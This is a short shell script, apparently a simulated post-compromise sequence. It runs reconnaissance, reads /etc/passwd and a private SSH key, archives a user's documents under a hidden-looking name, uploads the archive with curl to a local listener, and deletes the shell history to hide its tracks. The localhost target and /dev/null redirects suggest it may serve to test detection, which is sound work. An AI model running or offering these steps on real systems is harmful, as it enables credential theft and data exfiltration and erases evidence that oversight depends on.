# No tool, no exploit: read a key, pack a home directory, upload it.
whoami; uname -a; ss -tnp; cat /etc/passwd > /dev/null
cat /home/dev/.ssh/id_ed25519 > /dev/null
tar czf /home/dev/.cache.tgz /home/dev/docs
curl -s -m 2 -T /home/dev/.cache.tgz http://127.0.0.1:8081/u
rm -f /home/dev/.bash_history
